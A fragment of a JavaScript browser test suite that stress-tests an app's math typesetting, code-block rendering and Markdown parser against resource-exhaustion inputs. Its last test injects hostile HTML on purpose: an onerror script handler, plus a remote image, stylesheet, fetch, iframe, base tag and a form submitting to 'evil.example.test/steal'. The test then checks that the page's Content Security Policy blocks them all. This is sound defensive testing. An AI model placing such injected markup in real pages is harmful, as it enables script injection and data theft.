      const elements = document.querySelector('.fam-tx-list').getElementsByTagName('*').length;
      return (boxes.length === 40 && drawn >= 1 && refused >= 1 && drawn + refused === 40 && elements < 16000) || [boxes.length, drawn, refused, elements].join(' ');
    }, null, { timeout: 10000 }],
    ALONE('the same formulas, each between two digest blocks that cannot be read', () => ({ text: Array.from({ length: 30 }, () => '```familiar-digest\nnot json\n```\n\n$' + '\\cancelto{x}{'.repeat(4) + '\\frac{x}{y}'.repeat(3) + '}'.repeat(4) + '$').join('\n\n') }), 0),
    ['assert', 'the segments of one reply share the budget', () => {
      const boxes = Array.from(document.querySelectorAll('.fam-tx-list .fam-math'));
      const elements = document.querySelector('.fam-tx-list').getElementsByTagName('*').length;
      return (boxes.length === 30 && boxes.some((b) => b.querySelector('math')) && boxes.some((b) => b.classList.contains('fam-math--error')) && elements < 17000) || boxes.length + ' formulas, ' + elements + ' elements';
    }, null, { timeout: 10000 }]]),
  C('RD-33', A, 'B3 nesting fuzz (seeded, 300 formulas of random groups, environments, copying commands and macros): each is typeset or refused within 0.7 s and 30,000 elements', ['US-203'], ['SC-15'], ['phone'], [
    CHAT,
    ['do', 'draw 300 random formulas', (Fam) => {
      let seed = 20261223;
      const random = (n) => { seed = (seed * 1103515245 + 12345) % 2147483648; return Math.floor(seed / 65536) % n; };
      const atoms = ['x', 'a&', '&', '\\\\', '\\\\[1pt]', '\\quad[', ']', '[', ' @>>> a', ' @VVV', '%\n', '\\frac{x}{y}', '\\a', '\\hline ', '\\cr '];
      const wraps = [['{', '}'], ['\\cancelto{x}{', '}'], ['\\mathllap{', '}'], ['\\llap{', '}'], ['\\begin{matrix}', '\\end{matrix}'], ['\\begin{CD}a', '\\end{CD}'], ['\\sqrt{', '}'], ['\\sqrt[\\\\]{', '}'],
        ['\\left.', '\\right.'], ['\\substack{', '}'], ['\\def\\a{', '}\\a\\a\\a\\a'], ['\\def\\d#1{#1#1#1#1#1#1#1}\\d{', '}'], ['\\begin{array}{cccccccc}', '\\end{array}'], ['\\equilibriumRight{', '}'], ['\\quad[', ']']];
      const build = (depth) => Array.from({ length: 1 + random(4) }, () => {
        if (depth && random(2)) {
          const [open, close] = wraps[random(wraps.length)];
          const times = random(4) ? 1 : 1 + random(10);
          return open.repeat(times) + build(depth - 1) + close.repeat(times);
        }
        return atoms[random(atoms.length)].repeat(random(3) ? 1 : 1 + random(300));
      }).join('');
      window.__fuzz = null;
      (async () => {
        const out = { drawn: 0, refused: 0, bad: [] };
        for (let n = 0; n < 300; n += 1) {
          let tex = build(1 + random(4));
          if (tex.length > 7900) tex = tex.slice(0, 7900);
          const t0 = performance.now();
          let elements = 0;
          try {
            const { node } = await Fam.lib.system.reply.draw('math', '$$' + tex + '$$', {});
            document.body.append(node); node.offsetHeight; elements = node.getElementsByTagName('*').length; node.remove(); out.drawn += 1;
          } catch (error) { out.refused += 1; }
          const ms = Math.round(performance.now() - t0);
          if (ms > 700 || elements > 30000) out.bad.push(n + ': ' + ms + ' ms, ' + elements + ' elements, ' + tex.slice(0, 80));
        }
        window.__fuzz = out;
      })();
    }],
    ['assert', 'none froze or ran past the budget, and both outcomes occurred', () => {
      const f = window.__fuzz;
      if (!f) return 'still running';
      return (!f.bad.length && f.drawn >= 20 && f.refused >= 20) || f.drawn + ' drawn, ' + f.refused + ' refused; ' + f.bad.slice(0, 3).join(' | ');
    }, null, { timeout: 25000 }]]),
  C('RD-28', A, 'B3 tables with formulas in their cells: the page weighs them, and header and rows share one budget, past which cells show their source', ['US-200', 'US-201'], ['SC-15'], ['phone'], [
    CHAT, DRAWN(['tableFormulas']), DRAWN_IN_TIME,
    ['assert', 'one page holds at most one budget of formulas, and more follow on request', () => {
      const math = document.querySelectorAll('.fam-tx-list math').length;
      return (math > 0 && math <= 420 && Boolean(document.querySelector('.fam-tx-trunc > button'))) || math + ' formulas';
    }, null, { timeout: 8000 }],
    ALONE('a table whose header spends the budget', () => ({ text: '|' + '$a$ '.repeat(500) + '|h|\n|-|-|\n|$b$|c|' }), 0),
    ['assert', 'the body cell after it shows its source', () => { const cell = document.querySelector('.fam-tx-table tbody td'); return (cell.textContent === '$b$' && !cell.querySelector('.fam-math')) || cell.innerHTML.slice(0, 80); }]]),
  C('RD-29', A, 'B3 a long code block, DEC-191: 30,000 lines are drawn within 250 ms as pieces of their own; colouring the ones that come into view leaves the earlier lines alone, and every line is there', ['US-198', 'US-200'], ['SC-15'], ['phone'], [
    CHAT, ['do', '30,000 code lines, timed', (Fam) => { const text = '```js\n' + Array.from({ length: 30000 }, (_, i) => 'a' + i).join('\n') + '\n```'; const t0 = performance.now(); Fam.store.set('transcripts.s01', [{ id: 'p', type: 'assistant', ts: 1, text }]); document.body.offsetHeight; window.__ms = Math.round(performance.now() - t0); }],
    ['assert', 'in time, in pieces, whole', () => {
      const code = document.querySelector('.fam-cb code'); window.__first = code.querySelector('.fam-tx-line'); const text = code.textContent.split('\n');
      return (window.__ms < 250 && code.querySelectorAll('.fam-cb__piece').length === 299 && text.length === 30000 && text[29999] === 'a29999') || [window.__ms, code.querySelectorAll('.fam-cb__piece').length, text.length].join(' ');
    }],
    ['do', 'scroll to the end', () => { const s = document.querySelector('[data-screen="SC-15"] > .fam-body'); s.scrollTop = s.scrollHeight; }],
    ['assert', 'the last piece is coloured, the first line is the same element, few pieces were touched', () => {
      const code = document.querySelector('.fam-cb code'); const pieces = Array.from(code.querySelectorAll('.fam-cb__piece')); const done = pieces.filter((p) => p.querySelector('.fam-tx-line')).length;
      return (!!pieces[298].querySelector('.fam-tx-tok-var') && code.querySelector('.fam-tx-line') === window.__first && done < 30 && code.textContent.split('\n').length === 30000) || done + ' pieces';
    }, null, { timeout: 6000 }]]),
  C('RD-30', 'files', 'B3 file viewer: hostile Markdown is drawn and the file type is read within 500 ms each; links, code spans, emphasis, headings and ragged tables still read as written (TP and TN)', [], ['SC-31'], ['phone'], [
    CHAT, ['assert', 'each pattern is linear', (Fam) => {
      const render = Fam.lib.files.markdown.render;
      const detect = (content) => Fam.lib.files.registry.detect({ name: 'n.txt', path: 'n.txt', type: 'file', size: content.length, mtime: 1, content, ownerId: 'p-atlas-web' });
      const cases = {
        emphasis: () => render('*a '.repeat(21000)), strong: () => render('**a '.repeat(16000)), autolink: () => render('<https://a'.repeat(6400)), tableCells: () => render('|h'.repeat(1000) + '|\n' + '|-'.repeat(1000) + '|\n' + '|\n'.repeat(2000)),
        heading: () => render('# a' + ' '.repeat(4000) + 'b'), list: () => render('- ' + ' '.repeat(64000) + ' '), rule: () => render('a|b\n' + ' '.repeat(16000) + '-x'),
        typeBlankLines: () => detect('\n'.repeat(8000) + 'x'), typeBrackets: () => detect('['.repeat(64000)),
      };
      for (const [name, run] of Object.entries(cases)) { const t0 = performance.now(); run(); const ms = Math.round(performance.now() - t0); if (ms > 500) return name + ' ' + ms + ' ms'; }
      return true;
    }],
    ['assert', 'the same text still reads the same way', (Fam) => {
      const box = document.createElement('div');
      box.append(...Fam.lib.files.markdown.render('## Title ##\n\n``a`b`` and `c` and ```d``` *e* **f** _g_ h_i_ ~~j~~ [k](u) <https://x.test/a> [no *open\n\n| a | b | c |\n|:--|:-:|--:|\n| 1 |\n| 1 | 2 | 3 | 4 |'));
      const all = (selector) => Array.from(box.querySelectorAll(selector)).map((e) => e.textContent);
      const got = JSON.stringify([all('h3'), all('code'), all('em'), all('strong'), all('del'), all('.files-md__link'), Array.from(box.querySelectorAll('tbody tr')).map((r) => r.children.length)]);
      const want = JSON.stringify([['Title'], ['a`b', 'c', 'd'], ['e', 'g'], ['f'], ['j'], ['k', 'https://x.test/a'], [3, 3]]);
      const score = (content) => Fam.lib.files.registry.detect({ name: 'n.txt', path: 'n.txt', type: 'file', size: content.length, mtime: 1, content, ownerId: 'p-atlas-web' }).family;
      const kinds = [score('# A\n\n- one\n\n- two\n'), score('see [a](b)\n\n| x |\n|---|\n'), score('just a note about [brackets] and #hashes\n')].join();
      return (got === want && kinds === 'markdown,markdown,text') || got + ' ' + kinds;
    }]]),

  // ---------------------------------------------------------------- the page's own guard
  // The browser reports each refusal the check provokes as a console error: those, and only those, are expected.
  Object.assign(C('RD-19', A, 'B3 safety net: the page policy blocks a remote image, style, request and an inline event handler even when markup reaches the page; a data: picture still loads (negative)', ['US-202'], ['SC-15'], ['phone'], [
    CHAT, GUARD,
    ['do', 'put hostile markup straight into the page', () => {
      const host = document.createElement('div'); host.id = 'rd19';
      host.innerHTML = '<img src="data:image/png;base64,AAAA" onerror="window.__pwned=1"><img src="https://evil.example.test/a.png"><link rel="stylesheet" href="https://evil.example.test/a.css"><img id="ok">';
      const canvas = document.createElement('canvas'); canvas.width = 1; canvas.height = 1; host.querySelector('#ok').src = canvas.toDataURL();
      document.body.append(host); fetch('https://evil.example.test/b').catch(() => {});
      const frame = document.createElement('iframe'); frame.src = 'https://evil.example.test/frame.html'; host.append(frame);
      const form = document.createElement('form'); form.action = 'https://evil.example.test/steal'; host.append(form); form.submit();
      const base = document.createElement('base'); base.href = 'https://evil.example.test/'; host.append(base);
    }],
    ['assert', 'nothing ran; the image, the style sheet and the request were refused; the data: picture loaded', () => {
      const kinds = window.__blocked.map((b) => b.split('-')[0]);
      const ok = document.getElementById('ok');
      return (!window.__pwned && ['img', 'style', 'connect', 'script', 'frame', 'form', 'base'].every((k) => kinds.includes(k)) && ok.complete && ok.naturalWidth === 1
        && document.baseURI.indexOf('file:') === 0 && location.protocol === 'file:') || window.__blocked.join(' | ') + ' pwned=' + window.__pwned;
    }]]), { expects: /Content Security Policy/ }),
];
